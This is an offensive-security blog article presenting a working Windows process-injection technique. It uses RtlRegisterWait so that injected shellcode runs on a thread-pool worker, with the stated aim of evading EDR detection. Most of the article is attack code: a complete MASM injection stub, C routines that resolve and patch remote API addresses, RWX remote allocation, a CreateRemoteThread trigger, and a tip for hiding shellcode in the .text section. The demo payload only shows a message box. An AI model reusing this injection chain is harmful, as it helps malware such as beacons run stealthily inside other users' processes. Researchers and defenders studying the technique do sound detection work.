---
title: Abusing RtlRegisterWait to proxy shellcode execution through the windows thread pool (ntdll!TppWorkerThread)- locally & remotely.
image: /images/RtlRegisterWait-cover.jpg 
resources:
  - name: Full 2 Implementations 
    url: https://github.com/Ossipher/TP_WaitProxyInjection
---

# Thread Pool Wait-Callback Proxy Execution: Local & Remote Process Injection via `RtlRegisterWait`

> **Technique Classification:** Process Injection (`T1055`), Native API (`T1106`)  
> **Target Architecture:** Windows x64  
> **Scope:** Local Code Execution & Remote Cross-Process Injection  
> **Prerequisites:** C/C++, x64 MASM Assembly, Win32 / Native API Internals

## Note 

This technique does **not** eliminate the remote thread creation signal entirely. Calling `CreateRemoteThread` (or `NtCreateThreadEx`, 
APC, thread hijack, etc.) is still the Stage 1 trigger, and EDRs can observe it. What changes is:

1. **Payload attribution:** The payload is not tied to the remote thread's start address or lifetime; it runs on a different OS thread, and 
just a for the stub registration.
2. **Call stack separation:** The final payload's call stack looks like normal thread pool wait-callback activity 
instead of a direct private-memory thread entry.
3. **Thread lifetime separation:** The remote trigger thread is short-lived and exits after scheduling the wait; long-running payloads 
(e.g., a beacon) do not keep the suspicious remote thread alive.
4. **Optional Stage 1 alternatives:** The `CreateRemoteThread` trigger can be replaced with APC (`QueueUserAPC`), thread hijacking, 
or another execution primitive to reduce the remote-thread telemetry further. The MASM stub and thread pool proxy chain remain identical.

In short: `CreateRemoteThread` is used only to bootstrap the registration stub; the payload execution itself is proxied through the Windows thread pool, separating the injection trigger from the final payload execution.

---

## 1. Executive Summary

Modern endpoint detection and response (EDR) platforms heavily instrument thread creation primitives such as `CreateRemoteThread`, 
`NtCreateThreadEx`, and `QueueUserAPC`. Security researchers and malware authors continuously look for ways to execute code without 
spawning a new suspicious thread or triggering conventional injection telemetry.

**Thread Pool Wait-Callback Proxy Execution** abuses an undocumented Native API in `ntdll.dll` named `RtlRegisterWait`. Instead of creating 
a thread manually, the attacker registers a callback function with the Windows thread pool against a kernel object (such as an Event). 
When the object becomes signaled, the operating system's own thread pool worker thread (`ntdll!TppWorkerThread`) executes the callback.

Because execution is proxied through a legitimate OS thread pool mechanism:

- No `CreateRemoteThread` is required for the payload itself.
- The call stack originates from `ntdll!TppWorkerThread`, blending into normal system activity.
- The payload executes under the context of a trusted, OS-managed thread inside the target process.

This article covers the full internal mechanics, the local implementation using an executable `.text` section, and the 
remote two-stage cross-process injection using a flattened MASM stub, `VirtualAllocEx`, and a single remote thread trigger.

---

## 2. Background: Thread Pool and `RtlRegisterWait`

### 2.1 What is the Windows Thread Pool?

Windows maintains a pool of reusable worker threads managed by `ntdll.dll`. Rather than 
forcing applications to create a dedicated thread for every asynchronous task, the thread pool schedules 
work items onto a small set of worker threads (`TppWorkerThread`).

Common legitimate uses include:
- Asynchronous I/O completion callbacks
- Timer callbacks
- Wait callbacks on kernel objects

### 2.2 `RtlRegisterWait` vs `RegisterWaitForSingleObject`

`RtlRegisterWait` is an undocumented Native API exported by `ntdll.dll`. Its documented Win32 wrapper is `RegisterWaitForSingleObject` 
(exported by `kernel32.dll`), which simply forwards parameters to `RtlRegisterWait`.

| Feature       | `RegisterWaitForSingleObject` | `RtlRegisterWait`                      |
|---------      |-------------------------------|----------------------------------------|
| DLL           | `kernel32.dll`                | `ntdll.dll`                            |
| Documentation | Fully documented              | Undocumented / Native                  |
| Header        | `<windows.h>`                 | `<winternl.h>` or dynamic resolution   |
| Return Type   | `BOOL`                        | `NTSTATUS` (`0` = `STATUS_SUCCESS`)    |
| Typical Use   | Standard applications         | Internals, research, offensive tooling |

#### Native Signature

```c
NTSTATUS NTAPI RtlRegisterWait(
    PHANDLE NewWaitObject,
    HANDLE Object,
    PVOID Callback,
    PVOID Context,
    ULONG Milliseconds,
    ULONG Flags
);
```

**NewWaitObject**: Receives a handle used later for deregistration.
**Object**: Handle to the kernel object to wait on (must have SYNCHRONIZE access).
**Callback**: Function pointer invoked by the thread pool when Object signals or timeout occurs.
**Context**: User-defined pointer passed to the callback.
**Milliseconds**: Timeout in milliseconds, or INFINITE (0xFFFFFFFF).
**Flags**: Behavior flags, such as WT_EXECUTEONLYONCE (0x00000008).


## Deregistration

```c
NTSTATUS NTAPI RtlDeregisterWaitEx(
    HANDLE WaitHandle,
    HANDLE CompletionEvent
);
```

Passing INVALID_HANDLE_VALUE as CompletionEvent forces synchronous cleanup, waiting until any in-flight 
callback completes before returning.


# 3. Internal Mechanism & Local Implementation

1. A work item structure is allocated containing the target handle, callback pointer, context, timeout, and flags.
2. An internal cancellation event is created via NtCreateEvent.
3. The work item is queued to the thread pool via RtlQueueWorkItem.
4. A pool worker thread waits on both the target object handle and the cancellation event using NtWaitForMultipleObjects.
5. When the target object is signaled (or the timeout expires), the worker thread invokes the callback.
6. If WT_EXECUTEONLYONCE is not set, the worker re-enters the wait loop; otherwise, it exits after the callback returns.

The critical takeaway: the callback always executes on a thread pool worker thread inside the process that called RtlRegisterWait.

![alt text](/images/RtlRegisterWait-proxy-injection/windbgTPR.png)

Setting a breakpoint at the shellcode address, and viewing the callstack at the time of hitting. 
we see the above Screenshot.

### Frame 05 — ntdll!RtlUserThreadStart+0x21

This is the native user-mode entry point for every Windows thread. When the kernel initializes a thread, execution begins here. 
It receives the thread's start routine pointer and invokes it. If the start routine returns, `RtlUserThreadStart` 
terminates the thread cleanly via `RtlExitUserThread`.

### Frame 04 — KERNEL32!BaseThreadInitThunk+0x14

`RtlUserThreadStart` calls the standard Win32 thread bootstrap shim in kernel32.dll. `BaseThreadInitThunk` performs 
thread-local initialization and invokes the actual thread entry routine. For a thread pool worker, that routine is ntdll!TppWorkerThread.

### Frame 03 — ntdll!TppWorkerThread+0x456

Tpp stands for **Thread Pool Private**, the internal thread pool implementation in ntdll.dll. A thread pool worker does 
not exit after running a single callback; it sits in an infinite dispatch loop:

1. Waits on an internal queue event until a work item is available.
2. Dequeues the work item and reads its type flag (regular work item, wait callback, timer callback, I/O completion, etc.).
3. Switches on the type and calls the corresponding execution handler (TppExecuteWaitCallback, TppExecuteWorkCallback, etc.).
4. Performs post-execution bookkeeping (handles one-shot flags, releases resources, updates pool counters).
5. Loops back to wait for the next item.

The +0x456 offset is not the function entry; it is the specific instruction inside the loop where the wait-callback branch invokes 
TppExecuteWaitCallback. On a different Windows build, this offset will differ, but the symbolic frame remains TppWorkerThread.

### Frame 02 — ntdll!TppExecuteWaitCallback+0xa4

After dequeuing a wait-callback work item, the worker calls `TppExecuteWaitCallback`. This routine unwraps the internal TP_WAIT structure, 
retrieves the user callback pointer and context pointer, checks flags such as WT_EXECUTEONLYONCE, and prepares to invoke the callback wrapper.

### Frame 01 — ntdll!RtlpTpWaitCallback+0x9b

When you call `RtlRegisterWait`, ntdll does not pass your raw callback pointer directly to the thread pool. Instead, it wraps it in an internal 
trampoline named `RtlpTpWaitCallback`. When the thread pool executes this wrapper, the wrapper extracts your user callback (buf) 
and context (NULL) and calls:

```c
Callback(Context, TimerOrWaitFired);
```
The +0x9b offset is immediately after the call instruction that transferred execution into buf.

### Frame 00 — TP_LocalWaitProxyInjection!buf

This is your shellcode. As well for RWX you decide on the allocation...As allocating RWX memory with VirtualAlloc is a high-signal 
indicator for EDR. For a local loader, an alternative is to place the payload bytes directly into the .text section of 
the compiled binary at compile time using MSVC-specific pragmas and declspec:

```c
#pragma section(".text")
__declspec(allocate(".text")) unsigned char shellcode[] = {
    // shellcode bytes here
};
```



#  4. Remote Injection: Two-Stage Cross-Process Setup
## 4.1. Why RtlRegisterWait Cannot Be Called Cross-Process Directly

A handle and a function pointer are valid only within the address space of the process that owns them. You cannot pass your 
local event handle or your local callback address into another process's RtlRegisterWait.
Therefore, the registration, event creation, and event signaling must all happen inside the target process.

## 4.2. The Two-Stage Design

Stage 1 (Remote Setup & Trigger):
    Write the payload shellcode into executable memory in the target process.
    Write a minimal MASM stub into executable memory in the target process.
    Use a single remote execution primitive (such as CreateRemoteThread and i know, still using this function but
    you make it more robust with indirect syscall) to execute only the stub.

Stage 2 (Thread Pool Proxy):
    The stub runs inside the target and creates a local Event.
    The stub calls RtlRegisterWait targeting an internal callback function (MyCallback) and the local Event.
    The stub calls SetEvent to signal the Event.
    The stub calls RtlDeregisterWaitEx with INVALID_HANDLE_VALUE to wait for completion.
    The target's own thread pool worker (ntdll!TppWorkerThread) invokes MyCallback.
    MyCallback calls the separate remote payload address.


# 5. MASM Implementation
## 5.1. Flat Blob strategy 

Because we are dumping raw .text bytes into a unsigned char asm_Stub[] array and injecting them via VirtualAllocEx, 
normal EXTERN calls cannot be used. The linker is not involved at runtime, and ASLR randomizes module bases.

Instead, every external API call uses a 64-bit immediate placeholder:

```asm
mov rax, 1111111111111111h   ; [PATCH] CreateEventW
call rax
```

## 5.2 Full MASM Source

```asm
; Flow inside target process:
;   CreateEventW(NULL, FALSE, FALSE, NULL) -> hEvent
;   RtlRegisterWait(&hWait, hEvent, MyCallback, NULL, INFINITE, WT_EXECUTEONLYONCE)
;   SetEvent(hEvent) -> triggers the wait
;   Target thread pool (ntdll!TppWorkerThread) calls MyCallback
;   MyCallback jumps to the separate remote shellcode address
;   RtlDeregisterWaitEx(hWait, INVALID_HANDLE_VALUE) cleans up
;
; Patch slots:
;   1111111111111111h -> CreateEventW
;   2222222222222222h -> RtlRegisterWait
;   3333333333333333h -> SetEvent
;   4444444444444444h -> RtlDeregisterWaitEx
;   5555555555555555h -> Remote shellcode address
;   + internal LEA displacement for MyCallback (4 bytes)

OPTION CASEMAP:NONE

.code

PUBLIC TP_RemoteWaitProxyInjection
TP_RemoteWaitProxyInjection PROC FRAME

    ; --- Prologue ---
    ; Save non-volatile registers used across API calls
    push rbx
    push r12
    push r13
    .pushreg rbx
    .pushreg r12
    .pushreg r13

    ; Stack layout (0x50 bytes):
    ;   [rsp+00h..1Fh] = 32-byte shadow space
    ;   [rsp+20h]      = 5th arg slot (Milliseconds)
    ;   [rsp+28h]      = 6th arg slot (Flags)
    ;   [rsp+30h]      = local hWait (8 bytes)
    ;   [rsp+38h..4Fh] = padding for 16-byte alignment
    sub rsp, 50h
    .allocstack 50h
    .endprolog

    ; hEvent = CreateEventW(NULL, FALSE, FALSE, NULL)
    xor ecx, ecx
    xor edx, edx
    xor r8d, r8d
    xor r9d, r9d
    mov rax, 1111111111111111h      ; [PATCH] CreateEventW
    call rax

    ; Preserve hEvent across subsequent calls
    mov rbx, rax

    ; RtlRegisterWait(&hWait, hEvent, MyCallback, NULL,
    ;                 INFINITE, WT_EXECUTEONLYONCE)
    mov qword ptr [rsp+30h], 0      ; local hWait = NULL

    lea rcx, [rsp+30h]              ; PHANDLE NewWaitObject
    mov rdx, rbx                    ; HANDLE Object
    lea r8, MyCallback              ; Callback (MASM auto RIP-relative)
    xor r9d, r9d                    ; Context = NULL

    mov qword ptr [rsp+20h], 0FFFFFFFFh ; Milliseconds = INFINITE
    mov qword ptr [rsp+28h], 8          ; Flags = WT_EXECUTEONLYONCE

    mov rax, 2222222222222222h      ; [PATCH] RtlRegisterWait
    call rax

    ; Save hWait in non-volatile r12
    mov r12, [rsp+30h]

    ; SetEvent(hEvent)
    mov rcx, rbx
    mov rax, 3333333333333333h      ; [PATCH] SetEvent
    call rax

    ; RtlDeregisterWaitEx(hWait, INVALID_HANDLE_VALUE)
    mov rcx, r12
    mov rdx, -1
    mov rax, 4444444444444444h      ; [PATCH] RtlDeregisterWaitEx
    call rax

    ; --- Epilogue & clean ---
    add rsp, 50h
    pop r13
    pop r12
    pop rbx
    ret

TP_RemoteWaitProxyInjection ENDP

; MyCallback - executed by the target's thread pool worker.
MyCallback PROC FRAME
    push rbx
    .pushreg rbx
    sub rsp, 20h
    .allocstack 20h
    .endprolog

    mov rax, 5555555555555555h      ; [PATCH] shellcode address
    call rax                        ; execute shellcode; returns here

    add rsp, 20h
    pop rbx
    ret
MyCallback ENDP

END
```

Use `dumpbin` to get the shellcode from the obj file..

![alt text](/images/RtlRegisterWait-proxy-injection/objdump.png)

Extract it and prepare your array (here is a python script that does it for you :p) ..

[Emit Raw Machine Code from COFF Script](https://github.com/Ossipher/COFFArray/blob/main/coff_parser.py)


## 5.2 Computing Remote API Addresses
Because the DLL files on disk are identical across processes within the same boot session, the export offsets relative to 
the module base are constant. Compute the local export offset and add it to the remote base:

```c
uint64_t createeventw_offset = (uint64_t)GetProcAddress(LocalKernel32, "CreateEventW") - (uint64_t)LocalKernel32;
uint64_t remote_createeventw = remotekernel32 + createeventw_offset;
```

Repeat for SetEvent, RtlRegisterWait, and RtlDeregisterWaitEx.

```c
HMODULE LocalhNtdll = GetModuleHandleW(L"ntdll.dll");
HMODULE LocalKernel32 = GetModuleHandleW(L"kernel32.dll");
uint64_t remotekernel32 = GetModuleBase(hProcess, L"kernel32.dll");
uint64_t remotentdll    = GetModuleBase(hProcess, L"ntdll.dll");

uint64_t createeventw_offset = (uint64_t)GetProcAddress(LocalKernel32, "CreateEventW") - (uint64_t)LocalKernel32;
uint64_t setevent_offset     = (uint64_t)GetProcAddress(LocalKernel32, "SetEvent")     - (uint64_t)LocalKernel32;
uint64_t rtlregisterwait     = (uint64_t)GetProcAddress(LocalhNtdll, "RtlRegisterWait") - (uint64_t)LocalhNtdll;
uint64_t rtlderegwaitex      = (uint64_t)GetProcAddress(LocalhNtdll, "RtlDeregisterWaitEx") - (uint64_t)LocalhNtdll;

uint64_t remote_rtlregisterwait_offset     = remotentdll + rtlregisterwait;
uint64_t remote_rtlderegisterwaite_offset  = remotentdll + rtlderegwaitex;
uint64_t remote_createeventw_offset        = remotekernel32 + createeventw_offset;
uint64_t remote_setevent_offset            = remotekernel32 + setevent_offset;
```

Then proceed with scanning for each repeated byte pattern (0x11, 0x22, 0x33, 0x44, 0x55) and overwrite the 8-byte 
slot with the corresponding remote address.

```c
int findpattern(const unsigned char* data, size_t DataSize, unsigned char byteval) {
    for (size_t x = 0; x + 8 <= DataSize; x++) {
        bool match = true;
        for (int i = 0; i < 8; i++) {
            if (data[x + i] != byteval) {
                match = false;
                break;
            }
        }
        if (match) return (int)x;
    }
    return -1;
}

int offset_cew          = findpattern(asm_Stub, sizeof(asm_Stub), 0x11);
int offset_rtlre        = findpattern(asm_Stub, sizeof(asm_Stub), 0x22);
int offset_se           = findpattern(asm_Stub, sizeof(asm_Stub), 0x33);
int offset_rtldegex     = findpattern(asm_Stub, sizeof(asm_Stub), 0x44);
int offset_shellcode    = findpattern(asm_Stub, sizeof(asm_Stub), 0x55);

if (offset_cew < 0 || offset_rtlre < 0 || offset_se < 0 || offset_rtldegex < 0 || offset_shellcode < 0) {
    printf("[!] Pattern not found!\n");
    return FALSE;
}

memcpy(asm_Stub + offset_cew,       &remote_createeventw_offset, 8);
memcpy(asm_Stub + offset_rtlre,     &remote_rtlregisterwait_offset, 8);
memcpy(asm_Stub + offset_se,        &remote_setevent_offset, 8);
memcpy(asm_Stub + offset_rtldegex,  &remote_rtlderegisterwaite_offset, 8);
memcpy(asm_Stub + offset_shellcode, &pRemoteShellcodeAddress, 8);

int32_t rel = 0x55; // internal lea r8, MyCallback fix (blob-relative)
memcpy(asm_Stub + 0x36, &rel, 4);
```

## 5.3. Allocation

Two remote buffers are allocated with VirtualAllocEx(..., PAGE_EXECUTE_READWRITE):
    1. Payload shellcode buffer (buf[]).
    2. Patched stub buffer (asm_Stub[]).
Then use `WriteProcessMemory` to write both payload to the remote process ...

## 5.4. Triggering Execution
Only one remote execution primitive is required:

```c
HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)pRemoteStubExecution, NULL, 0, NULL);
if (hThread == NULL) {
    printf("[!] CreateRemoteThread failed with error [ %lu ] \n", GetLastError());
    return FALSE;
}
WaitForSingleObject(hThread, INFINITE);
```


# 6. Execution Walkthrough and Results

When the loader runs against notepad.exe:
    - Both remote module bases resolve to valid high addresses (kernel32.dll, ntdll.dll).
    - All five patterns are found and patched.
    - Both buffers are allocated and written.
    - CreateRemoteThread launches the stub.

    Inside notepad.exe:
        CreateEventW creates the Event.
        RtlRegisterWait registers MyCallback with the target's thread pool.
        SetEvent signals the Event.
        ntdll!TppWorkerThread invokes MyCallback.
        MyCallback calls the remote payload (MessageBoxA shellcode).
        RtlDeregisterWaitEx waits until the callback finishes.

*Note: Because MessageBoxA is called with hWnd = NULL from a thread pool worker inside notepad.exe, the message box can appear behind the 
Notepad window. Passing MB_TOPMOST | MB_SETFOREGROUND in the shellcode's uType resolves this.*



![alt text](/images/RtlRegisterWait-proxy-injection/TPR.png)